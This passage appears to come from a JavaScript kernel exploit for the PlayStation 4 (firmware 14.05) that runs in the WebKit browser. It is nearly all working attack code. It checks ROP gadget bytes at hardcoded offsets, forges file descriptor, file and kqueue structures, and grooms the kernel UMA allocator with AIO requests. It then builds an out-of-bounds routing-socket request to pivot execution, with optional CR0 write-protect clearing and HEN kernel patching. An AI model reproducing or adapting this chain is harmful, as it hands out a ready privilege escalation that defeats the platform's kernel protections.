      let cleanupErr = "";
      for (let k = found; k < held; k++) {
        const bd = await deleteBatch(k);
        if (!bd.ok) {
          cleanupErr = "batch" + (k + 1) + "-" + bd.reason;
          break;
        }
        lastStates = bd.states; lastErrs = bd.errs;
      }
      return { ok: cleanupErr === "", found: found, held: held,
               r0: r0, rHold: rHold, scanned: scan.length, scan: scan,
               cpu: pinnedCore, states: lastStates, errs: lastErrs,
               reason: cleanupErr };
    } finally {
      if (haveOrig) {
        try {
          env.callAddr(base.add32(CPU_SET_RVA),
            [3, 1, Q(0xffffffff, 0xffffffff), 16, origMask.at]);
        } catch (_) {}
      }
      try { sc(SYS_close, [soB]); } catch (_) {}
    }
  };
  const getFdLimit = function () {
    const want = [0x48, 0xc7, 0xc0, 0x59, 0x00, 0x00, 0x00,
                  0x49, 0x89, 0xca, 0x0f, 0x05];
    let stubOk = true;
    try {
      for (let i = 0; i < want.length; i++) {
        if ((p.read1(base.add32(GETDTABLESIZE_RVA + i)) & 0xff) !== want[i]) {
          stubOk = false;
          break;
        }
      }
    } catch (_) { stubOk = false; }
    if (!stubOk || typeof env.callAddr !== "function")
      return { ok: false, value: -1, reason: "getdtablesize stub unavailable" };
    try {
      const r = env.callAddr(base.add32(GETDTABLESIZE_RVA), []);
      const v = (r && typeof r.i32 === "number") ? r.i32 :
        ((r && r.low !== undefined) ? (r.low | 0) : -1);
      if (v < 0) {
        let e = -1;
        try { if (typeof env.errnoNow === "function") e = env.errnoNow(); } catch (_) {}
        return { ok: false, value: v,
                 reason: "getdtablesize returned " + v + " errno=" + e };
      }
      return { ok: true, value: v, reason: "" };
    } catch (e) {
      return { ok: false, value: -1,
               reason: "getdtablesize call: " + String(e) };
    }
  };
  const hexBytes = function (h) {
    h = String(h || "");
    const out = [];
    for (let i = 0; i + 1 < h.length; i += 2)
      out.push(parseInt(h.substr(i, 2), 16) & 0xff);
    return out;
  };
  const u64Bytes = function (v) {
    return [
      v.low & 0xff, (v.low >>> 8) & 0xff,
      (v.low >>> 16) & 0xff, (v.low >>> 24) & 0xff,
      v.hi & 0xff, (v.hi >>> 8) & 0xff,
      (v.hi >>> 16) & 0xff, (v.hi >>> 24) & 0xff
    ];
  };

  let webBase = null;
  let WK = null;
  let KQ = null;
  let henTable = null;
  const acceptHenTable = function (t) {
    if (!t || t.fw !== "14.05" ||
        (t.KEXEC_GADGET >>> 0) !== 0x171066 ||
        !Array.isArray(t.TEXT_SITES) ||
        !Array.isArray(t.SYSENT_SITES) ||
        t.TEXT_SITES.length !== 25 ||
        t.SYSENT_SITES.length !== 3 ||
        !Array.isArray(t.INVARIANTS) ||
        t.INVARIANTS.length !== 3)
      throw new Error("hen: unexpected patch table");
    let total = 0, dyn = 0;
    for (let i = 0; i < t.TEXT_SITES.length; i++) {
      const s = t.TEXT_SITES[i];
      if (!s || typeof s[0] !== "number" ||
          typeof s[2] !== "string" || (s[2].length & 1))
        throw new Error("hen: bad text site " + i);
      total += s[2].length / 2;
    }
    for (let i = 0; i < t.SYSENT_SITES.length; i++) {
      const s = t.SYSENT_SITES[i];
      if (!s || typeof s[0] !== "number")
        throw new Error("hen: bad sysent site " + i);
      if (s[1] === null) {
        total += 8; dyn++;
      } else {
        if (typeof s[2] !== "string" || (s[2].length & 1))
          throw new Error("hen: bad sysent site " + i);
        total += s[2].length / 2;
      }
    }
    if (dyn !== 1 || total > 0x200)
      throw new Error("hen: patch size plan invalid dyn=" + dyn + " total=" + total);
    henTable = t;
  };
  if (wpRequested || henRequested || elfldrRequested || kqRequested) {
    webBase = env.setup && env.setup.webBase;
    if (!webBase || webBase.low === undefined)
      return fail("kq/wp/hen: missing env.setup.webBase");
    if ((webBase.low & 0xfff) !== 0)
      return fail("kq/wp/hen: webBase not page aligned");
  }

  /* libkernel_web RVAs verified against the 14.05 module:
   *   +0xb5     pop rdi; pop rbp; ret
   *   +0x579    pop rsi; pop rbp; ret
   *   +0x127e4  pop rdx; add al,0; ret
   *   +0x2d163  sigsetjmp save entry (after signal-mask syscall)
   *   +0x2d1bc  siglongjmp restore entry (after signal-mask syscall)
   *   +0xf8     memcpy PLT stub; its GOT slot is +0x54e80.
   */
  const POP_RDI_RBP = A(0xb5);
  const POP_RSI_RBP = A(0x579);
  const POP_RDX = A(0x127e4);
  const SIGSETJMP_SAVE = A(0x2d163);
  const SIGLONGJMP_PIVOT = A(0x2d1bc);
  const MEMCPY_GOT = A(0x54e80);

  const checkBytes = function (name, addr, pat) {
    for (let i = 0; i < pat.length; i++) {
      const b = (p.read1(addr.add32(i)) & 0xff) >>> 0;
      if (b !== pat[i])
        throw new Error(name + " bytes mismatch at +" + i + ": got 0x" +
          b.toString(16) + " want 0x" + pat[i].toString(16));
    }
  };

  /* A repeated dry preflight (for example, the automatic OOBPREP run after
     CHAIN-DONE followed by the panel's SAFE PREFLIGHT click) must not run the
     AIO dry test, fd scans, or any other kernel 0x200 operation again. The
     first calibration's per-CPU UMA state is already armed. */
  if (dry && aioActive && aioReuseRequested && umaState &&
      (umaState.validated || umaState.failed) && !autoPre) {
    const early = await umaCalibrationSelfTest();
    if (early.ok && kqRequested &&
        (!umaState.kqPairs || !umaState.kqPairs.length)) {
      report("OOB KQ PAIRS n=0 reused=1");
      return { ok: false, dry: true, reusedUma: 1, uma: early,
               aioReuse: early,
               aioDry: { ok: false, skipped: true, reused: 1 },
               kq: 1,
               reason: "kq no adjacent AIO pair among held batches" };
    }
    return { ok: early.ok, dry: true, reusedUma: 1, uma: early,
             aioReuse: early,
             aioDry: { ok: early.ok, skipped: true, reused: 1 },
             kq: kqRequested ? 1 : 0,
             reason: early.reason || "" };
  }

  let memcpyAddr = null;
  try {
    checkBytes("pop rdi;pop rbp;ret", POP_RDI_RBP, [0x5f, 0x5d, 0xc3]);
    checkBytes("pop rsi;pop rbp;ret", POP_RSI_RBP, [0x5e, 0x5d, 0xc3]);
    checkBytes("pop rdx;add al,0;ret", POP_RDX, [0x5a, 0x04, 0x00, 0xc3]);
    checkBytes("sigsetjmp save", SIGSETJMP_SAVE,
      [0x48, 0x89, 0xf9, 0x48, 0x8b, 0x14, 0x24, 0x48]);
    checkBytes("siglongjmp restore", SIGLONGJMP_PIVOT,
      [0x48, 0x89, 0xfa, 0x89, 0xf0, 0x48, 0x8b, 0x0a]);
    /* libkernel_web sceKernelSendNotificationRequest(api, req, size, blocking).
       It lazily runs the /dev/notification0/1 initializer and writes the
       0xC30-byte request; no elfldr/kexec gate is involved. */
    checkBytes("sceKernelSendNotificationRequest", base.add32(0x6cf0),
      [0x55, 0x48, 0x89, 0xe5, 0x41, 0x57, 0x41, 0x56,
       0x41, 0x54, 0x53]);
    /* PS4 libkernel_web uses simple PLT jmp stubs with no lazy resolver
       (memcpy is SCE relocation type 7, kind "PLT", GOT +0x54e80), so the
       loader fills the GOT before user code runs. */
    memcpyAddr = p.read8(MEMCPY_GOT);
    if (!memcpyAddr || (memcpyAddr.low === 0 && memcpyAddr.hi === 0))
      throw new Error("memcpy GOT slot is unresolved");
    if (memcpyAddr.hi === 0 && memcpyAddr.low < 0x1000000)
      throw new Error("memcpy GOT value looks like a small stub: " + hex(memcpyAddr));
    const dlo = (memcpyAddr.low - base.low) >>> 0;
    const borrow = memcpyAddr.low < base.low ? 1 : 0;
    const dhi = (memcpyAddr.hi - base.hi - borrow) >>> 0;
    if (dhi === 0 && dlo < 0x90000)
      throw new Error("memcpy GOT points inside libkernel_web: " + hex(memcpyAddr));

    if (wpRequested) {
      /* Exact WebKit gadget table validated by env setup; re-check the ones
         used by the opt-in CR0.WP clear test chain. */
      const wkPat = [
        ["wk pop rdi", 0x2214d60, [0x5f, 0xc3]],
        ["wk pop rsi", 0xbe855, [0x5e, 0xc3]],
        ["wk pop rdx", 0x84b6ca, [0x5a, 0xc3]],
        ["wk pop rcx", 0x128bafe, [0x59, 0xc3]],
        ["wk pop r8", 0x19276a1, [0x47, 0x58, 0xc3]],
        ["wk pop r9", 0x19f15a1, [0x47, 0x59, 0xc3]],
        ["wk pop rax", 0x2ec83, [0x58, 0xc3]]
      ];
      for (let i = 0; i < wkPat.length; i++)
        checkBytes(wkPat[i][0], webBase.add32(wkPat[i][1]), wkPat[i][2]);
      WK = {
        popRdi: webBase.add32(0x2214d60),
        popRsi: webBase.add32(0xbe855),
        popRdx: webBase.add32(0x84b6ca),
        popRcx: webBase.add32(0x128bafe),
        popR8: webBase.add32(0x19276a1),
        popR9: webBase.add32(0x19f15a1),
        popRax: webBase.add32(0x2ec83)
      };
    }

    if (kqRequested) {
      /* 14.05 kqueue victim gadgets and the libkernel_web epilogue. */
      const kqPat = [
        ["kq pop rdi", 0x2214d60, [0x5f, 0xc3]],
        ["kq pop rax", 0x2ec83, [0x58, 0xc3]],
        ["kq load [rdi]", 0xfd680, [0x48, 0x8b, 0x07, 0xc3]],
        ["kq store [rdi]", 0x1f85b, [0x48, 0x89, 0x07, 0xc3]],
        ["kq pivot", 0x2b1b02e, [0x48, 0x89, 0xfc, 0xc3]],
        ["kq pop rsp", 0x14828, [0x5c, 0xc3]]
      ];
      for (let i = 0; i < kqPat.length; i++)
        checkBytes(kqPat[i][0], webBase.add32(kqPat[i][1]), kqPat[i][2]);
      checkBytes("kq epilogue", A(0x4580),
        [0x48, 0x8d, 0x65, 0xd8, 0x5b, 0x41, 0x5c, 0x41, 0x5d,
         0x41, 0x5e, 0x41, 0x5f, 0x5d, 0xc3]);
      const stubPat = [
        [SYS_pipe, "pipe", [0x48, 0xc7, 0xc0, 0x2a, 0x00, 0x00, 0x00,
          0x49, 0x89, 0xca, 0x0f, 0x05]],
        [SYS_kqueue, "kqueue", [0x48, 0xc7, 0xc0, 0x6a, 0x01, 0x00, 0x00,
          0x49, 0x89, 0xca, 0x0f, 0x05]],
        [SYS_kevent, "kevent", [0x48, 0xc7, 0xc0, 0x6b, 0x01, 0x00, 0x00,
          0x49, 0x89, 0xca, 0x0f, 0x05]]
      ];
      for (let i = 0; i < stubPat.length; i++) {
        const sa = env.stubFor(stubPat[i][0]);
        if (!sa) throw new Error("kq stub " + stubPat[i][1] + " missing");
        checkBytes("kq stub " + stubPat[i][1], sa, stubPat[i][2]);
      }
      /* Userland cli;ret for stage 1 (before kbase is leaked).  KQ stage
         chains do not append STI; the syscall return restores user RFLAGS
         after the epilogue is back on the kernel stack. */
      let kqUserCliOk = false;
      try {
        kqUserCliOk =
          ((p.read1(base.add32(0x357c5)) & 0xff) === 0xfa &&
           (p.read1(base.add32(0x357c6)) & 0xff) === 0xc3);
      } catch (_) {}
      report("OOB KQ USER CLI ok=" + (kqUserCliOk ? 1 : 0));
      KQ = {
        popRdi: webBase.add32(0x2214d60),
        popRax: webBase.add32(0x2ec83),
        loadRax: webBase.add32(0xfd680),
        storeRax: webBase.add32(0x1f85b),
        pivot: webBase.add32(0x2b1b02e),
        popRsp: webBase.add32(0x14828),
        userCli: base.add32(0x357c5),
        userCliOk: kqUserCliOk,
        epilogue: A(0x4580)
      };
    }

    if (henRequested && typeof window !== "undefined" && window.__HEN1405)
      acceptHenTable(window.__HEN1405);
  } catch (e) {
    return fail("preflight: " + String(e && e.message ? e.message : e));
  }

  const req = alloc(0x200);
  const fakeFd = alloc(0x100);
  const fakeFlags = alloc(0x40);
  const fdMapFake = alloc(0x40);
  const fakeFile = alloc(0x100);
  const opsSave = alloc(0x40);
  const opsPivot = alloc(0x40);
  const leakBuf = alloc(0x40);
  const template = alloc(0x80);
  const ropStack = alloc(0x1000);
  const savedJmp = alloc(0x100);
  const readBuf = alloc(0x40);
  const cr4Buf = alloc(0x10);
  const cr3Buf = alloc(0x10);
  const cr0Buf = alloc(0x10);
  const critBuf = alloc(0x10);
  const flagBuf = alloc(0x10);
  const wpCritSetBuf = alloc(0x10);
  const wpCritOrigBuf = alloc(0x10);
  const wpVerifyBuf = alloc(0x10);
  const wpAfterBuf = alloc(0x10);
  const henPatchData = alloc(0x200);
  const henReadBuf = alloc(0x40);
  /* Kqueue victim buffers (used only when kq=1). */
  const kqFake = alloc(0x100);
  const kqKnlist = alloc(0x80);
  const kqFop = alloc(0x40);
  const kqSaved = alloc(0x80);
  const kqPrev1 = alloc(0x10);
  const kqPrev2 = alloc(0x10);
  const kqPrev3 = alloc(0x10);
  const kqPrev4 = alloc(0x10);
  const kqPrev5 = alloc(0x10);
  const kqOutPfd = alloc(0x10);
  const kqOutFiles = alloc(0x10);
  const kqOutFlags = alloc(0x10);
  const kqOutNfiles = alloc(0x10);
  const kqOutFlagsQ = alloc(0x10);
  const kqEvChange = alloc(0x20);
  const kqEventBuf = alloc(0x100);
  const kqTs = alloc(0x10);
  const kqPipeBuf = alloc(0x10);
  const kqName = alloc(0x10);
  const kqOne = alloc(0x10);
  const kqZero = alloc(0x10);
  const kqFlagsNew = alloc(0x10);

  let pid = 0;
  try {
    pid = sc(SYS_getpid, []).i32;
    if (pid < 0) return fail("getpid failed");
  } catch (e) {
    return fail("getpid: " + String(e));
  }

  opsSave.u8.fill(0);
  opsPivot.u8.fill(0);
  putQ(opsSave.dv, 0, SIGSETJMP_SAVE);
  putQ(opsPivot.dv, 0, SIGLONGJMP_PIVOT);

  kqFake.u8.fill(0);
  kqKnlist.u8.fill(0);
  kqFop.u8.fill(0);
  kqSaved.u8.fill(0x5a);
  putQ(kqKnlist.dv, 0x08, SIGSETJMP_SAVE);
  putQ(kqKnlist.dv, 0x28, kqSaved.at);
  if (KQ) putQ(kqFop.dv, 0x18, KQ.pivot);
  kqName.u8.set([0x6b, 0x71, 0x75, 0x65, 0x75, 0x65, 0, 0], 0);
  kqOne.u8.fill(0);
  kqOne.u8[0] = 0x41;
  kqZero.u8.fill(0);
  kqTs.u8.fill(0);
  kqPipeBuf.u8.fill(0);
  kqEvChange.u8.fill(0);
  kqEventBuf.u8.fill(0);
  kqFlagsNew.u8.fill(0);

  fakeFd.u8.fill(0);
  fakeFlags.u8.fill(0);
  fdMapFake.u8.fill(0);
  fakeFile.u8.fill(0);
  putQ(fakeFd.dv, 19 * 8, fakeFile.at);

  /* First read: fd19 -> fakeFile -> f_ops->fo_read = sigsetjmp save entry. */
  putQ(fakeFile.dv, 0x08, opsSave.at);
  fakeFile.dv.setUint32(0x20, 1, true);
  fakeFile.dv.setUint32(0x24, 3, true);
  putQ(fakeFile.dv, 0x28, 0x1000);

  const dst6 = [0x20, 0x01, 0x48, 0x60, 0x48, 0x60, 0, 0, 0, 0, 0, 0, 0, 0, 0x88, 0x88];
  req.u8.fill(0x5a);
  req.u8.fill(0, 0, 0x98);
  req.dv.setUint16(0, 0x200, true);
  req.u8[2] = 5;
  req.u8[3] = 4;
  req.dv.setInt32(0x0c, 0x51, true);
  req.dv.setInt32(0x10, pid, true);
  req.dv.setInt32(0x14, 0x9300, true);
  req.u8.fill(0, 0x98, 0x98 + 0x1c);
  req.u8[0x98] = 0x1c;
  req.u8[0x99] = 0x1c;
  for (let i = 0; i < 16; i++) req.u8[0xa0 + i] = dst6[i];
  req.dv.setUint32(0xb0, 0, true);
  req.u8[0xb8] = 0x08;
  req.u8[0xb9] = 0x12;
  req.u8[0xc0] = 0x10;
  req.u8[0xc1] = 0;

  const pay = 0x188;
  /* Pick the fake fd from the pre-calibration fd scan and reserve a stat
     buffer before the fresh UMA calibration.  No full fd scan or allocation
     is allowed between the calibration and the X free/exact sequence. */
  let kqPlanLowFd = -1, kqPlanFakeFd = -1, kqFakeStat = null;
  if (kqRequested) {
    /* struct kqueue prefix: valid unlocked mtx, kq_refcnt=0, kq_list=0,
       kq_head.tqh_first=fake knote.  kq+0x38/+0x40 stay real. */
    putQ(req.dv, pay + 0x00, kqName.at);
    req.dv.setUint32(pay + 0x08, 0x01430000, true);
    req.dv.setUint32(pay + 0x0c, 0, true);
    putQ(req.dv, pay + 0x10, 0);
    putQ(req.dv, pay + 0x18, 4);
    req.dv.setUint32(pay + 0x20, 0, true);
    req.dv.setUint32(pay + 0x24, 0, true);
    putQ(req.dv, pay + 0x28, 0);
    putQ(req.dv, pay + 0x30, kqFake.at);
  } else {
    putQ(req.dv, pay + 0x00, fakeFd.at);
    putQ(req.dv, pay + 0x08, fakeFlags.at);
    putQ(req.dv, pay + 0x10, 0);
    putQ(req.dv, pay + 0x18, 0);
    putQ(req.dv, pay + 0x20, 0);
    req.dv.setUint32(pay + 0x28, 0x14, true);
    req.dv.setUint32(pay + 0x2c, 0, true);
    putQ(req.dv, pay + 0x30, fdMapFake.at);
  }

  report("OOB PREFLIGHT libkernel=" + hex(base) +
    " sigsetjmp=" + hex(SIGSETJMP_SAVE) +
    " siglongjmp=" + hex(SIGLONGJMP_PIVOT) +
    " memcpy=" + hex(memcpyAddr) + " memcpyResolved=1");
  report("OOB PREFLIGHT request len=0x200 flags=0x51 dst=2001:4860:4860::8888" +
    " gatewayTail=0xc0 reportEnd=0x138 oobLen=0x38 oobSource=0x188");
  report("OOB PREFLIGHT fakeFd=" + hex(fakeFd.at) +
    " fakeFile=" + hex(fakeFile.at) +
    " opsSave=" + hex(opsSave.at) +
    " opsPivot=" + hex(opsPivot.at) +
    " savedJmp=" + hex(savedJmp.at) +
    " rop=" + hex(ropStack.at));
  if (wpRequested)
    report("OOB PREFLIGHT wp=1 webkit=" + hex(webBase) + " wpGadgets=ok");
    if (henRequested && !kqRequested)
      report("OOB PREFLIGHT hen=1 table=" +
        (henTable ? "ok patches=28" : "deferred") + " bias=0x800000");
  if (kqRequested)
    report("OOB PREFLIGHT kq=1 webkit=" + hex(webBase) +
      " kqueueStub=" + hex(env.stubFor(SYS_kqueue)) +
      " keventStub=" + hex(env.stubFor(SYS_kevent)) +
      " pipeStub=" + hex(env.stubFor(SYS_pipe)) +
      " kqGadgets=ok");
  if (kqTraceLevel >= 4) traceKqNow(4);

  const kqFindPairs = function (st) {
    if (!st || !st.addrByBatch) return [];
    const held = [];
    for (let i = 0; i < st.held; i++) {
      if (!st.valid[i] || !st.addrByBatch[i]) continue;
      held.push({ i: i, a: st.addrByBatch[i] });
    }
    const out = [];
    for (let a = 0; a < held.length; a++) {
      const want = held[a].a.add32(0x200);
      for (let b = 0; b < held.length; b++) {
        if (held[a].i === held[b].i) continue;
        if (sameAddr(held[b].a, want)) {
          out.push({ x: held[a].i, y: held[b].i,
                     xAddr: held[a].a, yAddr: held[b].a });
        }
      }
    }
    return out;
  };

  if (kqRequested) {
    if (dry) {
      if (!kqPipe) {
        kqPipeBuf.u8.fill(0);
        const pr = sc(SYS_pipe, [kqPipeBuf.at]);
        if (pr.i32 !== 0)
          return fail("kq pipe failed: r=" + String(pr.i32) +
            " errno=" + String(env.errnoNow ? env.errnoNow() : -1));
        const rfd = kqPipeBuf.dv.getInt32(0, true);
        const wfd = kqPipeBuf.dv.getInt32(4, true);
        if (rfd < 0 || wfd < 0 || rfd >= 20 || wfd >= 20) {
          try { if (rfd >= 0) sc(SYS_close, [rfd]); } catch (_) {}
          try { if (wfd >= 0) sc(SYS_close, [wfd]); } catch (_) {}
          return fail("kq pipe fds out of range r=" + rfd + " w=" + wfd);
        }
        const w = sc(SYS_write, [wfd, kqOne.at, 1]);
        if (w.i32 !== 1) {
          try { sc(SYS_close, [rfd]); } catch (_) {}
          try { sc(SYS_close, [wfd]); } catch (_) {}
          return fail("kq pipe prefill failed: w=" + String(w.i32));
        }
        kqPipe = { rfd: rfd, wfd: wfd };
        report("OOB KQ PIPE rfd=" + rfd + " wfd=" + wfd + " prefill=1");
      }
    } else if (!kqPipe) {
      return fail("kq pipe missing; run the safe preflight first");
    }
  }
  if (kqTraceLevel >= 4) traceKqNow(4);

  const fdScan0 = scanOpenFds();
  const fdLimit = getFdLimit();
  let fdLimitOk = fdLimit.ok;
  let fdLimitReason = fdLimit.reason;
  if (fdLimitOk && fdLimit.value <= 0) {
    fdLimitOk = false;
    fdLimitReason = "fdlimit " + fdLimit.value + " <= 0";
  }
  if (fdLimitOk && fdScan0.ok && fdScan0.open.length) {
    let maxOpen = -1;
    for (let i = 0; i < fdScan0.open.length; i++)
      if (fdScan0.open[i] > maxOpen) maxOpen = fdScan0.open[i];
    if (fdLimit.value <= maxOpen) {
      fdLimitOk = false;
      fdLimitReason = "fdlimit " + fdLimit.value + " <= max open fd " + maxOpen;
    }
  }
  report("OOB PREFLIGHT fdscan=" + (fdScan0.ok ? "ok" : "unavailable") +
    " open=" + fdList(fdScan0.open) + " high=" + fdList(fdScan0.high) +
    " range=0.." + FD_SCAN_MAX +
    " fdlimit=" + (fdLimitOk ? String(fdLimit.value) : "unavailable") +
    (fdAllow ? " fdallow=1" : "") +
    (fdScan0.ok ? "" : " reason=" + fdScan0.reason) +
    (fdLimitOk ? "" : " fdlimitReason=" + fdLimitReason));
  if (fdLimitOk && fdLimit.value <= 20)
    report("OOB PREFLIGHT fdlimit<=20; the embedded 20-fd table cannot grow under the current limit");
  if (fdScan0.ok && fdScan0.high.length)
    report("OOB PREFLIGHT WARNING open fds >=20 (" + fdList(fdScan0.high) +
      "); the embedded 20-fd-table restore would be wrong");
  if (kqTraceLevel >= 4) traceKqNow(4);

  let aioStubOk = null;
  if (aioRequested) {
    aioStubOk = aioStubReady();
    report("OOB AIO STUB ok=" + (aioStubOk ? 1 : 0) +
      " active=" + (aioActive ? 1 : 0) + " batches=" + aioRequestedN);
    if (kqTraceLevel >= 4) traceKqNow(4);
    if (aioActive && !aioStubOk)
      return fail("aio stub unavailable");
  }
  if (dry) {
    let aioDry = null;
    if (aioActive) {
      aioDry = await aioDrySelfTest();
      report("OOB AIO DRY ok=" + (aioDry.ok ? 1 : 0) +
        (aioDry.reason ? " reason=" + aioDry.reason : "") +
        (aioDry.states ? " states=" + aioDry.states.join(",") : "") +
        (aioDry.errs ? " errs=" + aioDry.errs.join(",") : ""));
      if (kqTraceLevel >= 4) traceKqNow(4);
      if (!aioDry.ok)
        return fail("aio dry failed: " + aioDry.reason);
    }
    /* The automatic post-chain kqueue preflight is deliberately light: the
       exact now performs its own fresh UMA calibration immediately before
       the pair/exact sequence.  Running a full calibration here as well
       doubles the memory footprint and overlaps the chain's late S7 work. */
    if (kqRequested && autoPre) {
      report("OOB KQ PREF light=1; UMA calibration deferred to RUN KQUEUE OOB");
      if (kqTraceLevel >= 4) traceKqNow(4);
      return { ok: true, dry: true, aioDry: aioDry, aioReuse: null,
               kq: 1, kqPrefLight: 1 };
    }
    let aioReuse = null, umaCal = null;
    if (aioActive && aioReuseRequested) {
      umaCal = await umaCalibrationSelfTest();
      report("OOB UMA CAL ok=" + (umaCal.ok ? 1 : 0) +
        " reused=" + (umaCal.reused || 0) +
        " cpu=" + (umaCal.cpu !== undefined ? umaCal.cpu : "none") +
        " cpus=" + (umaCal.cpus && umaCal.cpus.length ?
          umaCal.cpus.join(",") : "none") +
        " probes=" + (umaCal.probes || 0) +
        (umaCal.markers && umaCal.markers.length
          ? " markers=" + umaCal.markers.join(",") : "") +
        " d=" + (umaCal.d || 0) +
        " pool=" + (umaCal.pool || 0) +
        " held=" + (umaCal.held || 0) +
        " queue=" + (umaCal.queue || 0) +
        " mapped=" + (umaCal.mapped || 0) +
        " risky=" + (umaCal.risky || 0) +
        " known=" + (umaCal.known || 0) +
        " mapRetries=" + (umaCal.mapRetries || 0) +
        " initialDrains=" + (umaCal.initialDrains || 0) +
        " drainIndex=" + (umaCal.drainIndex !== undefined ?
          umaCal.drainIndex : -1) +
        " validationIndex=" + (umaCal.validationIndex !== undefined ?
          umaCal.validationIndex : -1) +
        " y=" + (umaCal.y ? hex(umaCal.y) : "none") +
        " phase=" + (umaCal.phase || "none") +
        (umaCal.reason ? " reason=" + umaCal.reason : ""));
      if (umaCal.mapRetryReasons && umaCal.mapRetryReasons.length)
        report("OOB UMA RETRY used=" + umaCal.mapRetryReasons.length +
          " last=" + umaCal.mapRetryReasons[umaCal.mapRetryReasons.length - 1]);
      if (!umaCal.ok) {
        const fr = fail("uma calibration failed: " + umaCal.reason);
        fr.uma = umaCal;
        fr.mapRetries = umaCal.mapRetries || 0;
        if (umaCal.mapRetryReasons)
          fr.mapRetryReasons = umaCal.mapRetryReasons.slice();
        return fr;
      }
      if (kqRequested && umaState) {
        const kqPairs = kqFindPairs(umaState);
        umaState.kqPairs = kqPairs;
        let ptext = "";
        for (let i = 0; i < kqPairs.length && i < 4; i++) {
          ptext += (i ? " " : "") + kqPairs[i].x + "/" + kqPairs[i].y + ":" +
            hex(kqPairs[i].xAddr) + "->" + hex(kqPairs[i].yAddr);
        }
        report("OOB KQ PAIRS n=" + kqPairs.length +
          (ptext ? " pairs=" + ptext : ""));
        if (!kqPairs.length) {
          const fr = fail("kq no adjacent AIO pair among held batches");
          fr.uma = umaCal;
          return fr;
        }
      }
      aioReuse = umaCal;
    }
    report("OOB PREFLIGHT ONLY (dry=1); no OOB request was sent");
    return { ok: true, dry: true, aioDry: aioDry, aioReuse: aioReuse,
             uma: umaCal, kq: kqRequested ? 1 : 0 };
  }

  const umaMode = !!(aioActive && aioReuseRequested);
  if (umaMode) {
    if (henRequested && !kqRequested) {
      if (!umaState || !umaState.mapped || !umaState.henReady ||
          !umaState.henSlot)
        return fail("HEN placement is not armed; a successful basic exact is required");
    } else if (!(kqRequested && !dry) &&
               (!umaState || !umaState.validated || umaState.fatal ||
                umaState.exhausted || !umaState.mapped)) {
      return fail("uma calibration required before exact OOB" +
        (!umaState || !umaState.mapped ? " (candidate mapping required)" : "") +
        (umaState && umaState.reason ? ": " + umaState.reason : ""));
    }
  }
  if (kqRequested && umaState && umaState.kqUsed)
    return fail("kq exact already used in this process; use a fresh WebProcess for another run");

  if (!fdAllow && !fdScan0.ok)
    return fail("fd scan unavailable before socket: " + fdScan0.reason);
  const lowOpen = fdScan0.open.filter(function (fd) { return fd < 20; }).length;
  if (!fdAllow && fdScan0.ok && (fdScan0.high.length || lowOpen >= 20))
    return fail("fd check failed: high=" + fdList(fdScan0.high) +
      " lowOpen=" + lowOpen +
      "; embedded 20-fd-table restore unsafe; use fdallow=1 to override");

  const sr = sc(SYS_socket, [17, 3, 0]);
  let so = sr.i32;
  if (so < 0)
    return fail("socket(PF_ROUTE) failed: " + String(so));

  const fdScan1 = scanOpenFds();
  report("OOB FD CHECK routeFd=" + so + " fdscan=" +
    (fdScan1.ok ? "ok" : "unavailable") + " open=" + fdList(fdScan1.open) +
    " high=" + fdList(fdScan1.high) +
    (fdScan1.ok ? "" : " reason=" + fdScan1.reason));
  if (!fdAllow && !fdScan1.ok) {
    try { sc(SYS_close, [so]); } catch (_) {}
    return fail("fd scan unavailable after socket: " + fdScan1.reason);
  }
  if (!fdAllow && fdScan1.ok && fdScan1.open.indexOf(so) < 0) {
    try { sc(SYS_close, [so]); } catch (_) {}
    return fail("fd scan did not include routeFd=" + so +
      "; fcntl fd scan is not reliable for sockets");
  }
  if (!fdAllow && (so >= 20 || (fdScan1.ok && fdScan1.high.length))) {
    try { sc(SYS_close, [so]); } catch (_) {}
    return fail("fd check after socket failed: routeFd=" + so +
      (fdScan1.ok && fdScan1.high.length
        ? " high=" + fdList(fdScan1.high) : "") +
      "; embedded 20-fd-table restore unsafe; use fdallow=1 to override");
  }
  if (kqRequested) {
    if (!fdScan1.ok) {
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq fd scan unavailable: " + fdScan1.reason);
    }
    if (!kqPipe ||
        fdScan1.open.indexOf(kqPipe.rfd) < 0 ||
        fdScan1.open.indexOf(kqPipe.wfd) < 0) {
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq pipe fds not visible in fd scan");
    }
    const kqLowOpen = fdScan1.open.filter(function (fd) { return fd < 20; }).length;
    if (kqLowOpen > 18) {
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq needs two free fds below20; lowOpen=" + kqLowOpen);
    }
    const kqLowSet = new Array(20).fill(false);
    for (let i = 0; i < fdScan1.open.length; i++) {
      const fd = fdScan1.open[i];
      if (fd >= 0 && fd < 20) kqLowSet[fd] = true;
    }
    for (let fd = 0; fd < 20; fd++) {
      if (kqLowSet[fd]) continue;
      if (kqPlanLowFd < 0) kqPlanLowFd = fd;
      kqPlanFakeFd = fd;
    }
    if (kqPlanLowFd < 0 || kqPlanFakeFd < 0 ||
        kqPlanLowFd === kqPlanFakeFd) {
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq fd plan needs two free fds below20");
    }
    try { kqFakeStat = env.alloc(0x200); }
    catch (e) {
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq stat buffer alloc: " + String(e));
    }
  }

  let aioState = null, aioDel = null, aioPoll = null;
  let umaExact = false, umaCand = -1, umaDrainIdx = -1;
  let umaCandAddr = null, umaSlotAddr = null;
  let umaProbeSlot = null, umaPoll = null, umaDel = null;
  if (umaMode) {
    /* A dry preflight may have run many seconds/minutes earlier, and the
       browser's own 0x200 traffic can change the per-CPU UMA magazines at
       any time.  Recalibrate and remap immediately before the kqueue exact,
       then keep the report channel quiet until the exact OOB write. */
    if (!dry && kqRequested) {
      deferKqReports = true;
      if (kqTraceLevel >= 3) {
        /* Flush preflight evidence before the fresh calibration starts. */
        traceKqNow(3);
        rawReport("OOB KQ EXACT-PRE refresh=1");
      }
      if (umaState) {
        if (!umaState.validated || umaState.fatal || umaState.failed ||
            umaState.exhausted || !umaState.mapped) {
          try { sc(SYS_close, [so]); } catch (_) {}
          return fail("kq refresh requires valid UMA preflight state");
        }
        const oldU = umaState;
        report("OOB KQ REFRESH start oldcpu=" + oldU.core +
          " oldprobes=" + (oldU.probes || 0) +
          " oldmapped=" + (oldU.mappedN || 0) +
          " oldheld=" + (oldU.held || 0) +
          " oldqueue=" + (oldU.queue ? oldU.queue.length : 0) +
          " oldy=" + (oldU.y ? hex(oldU.y) : "none"));
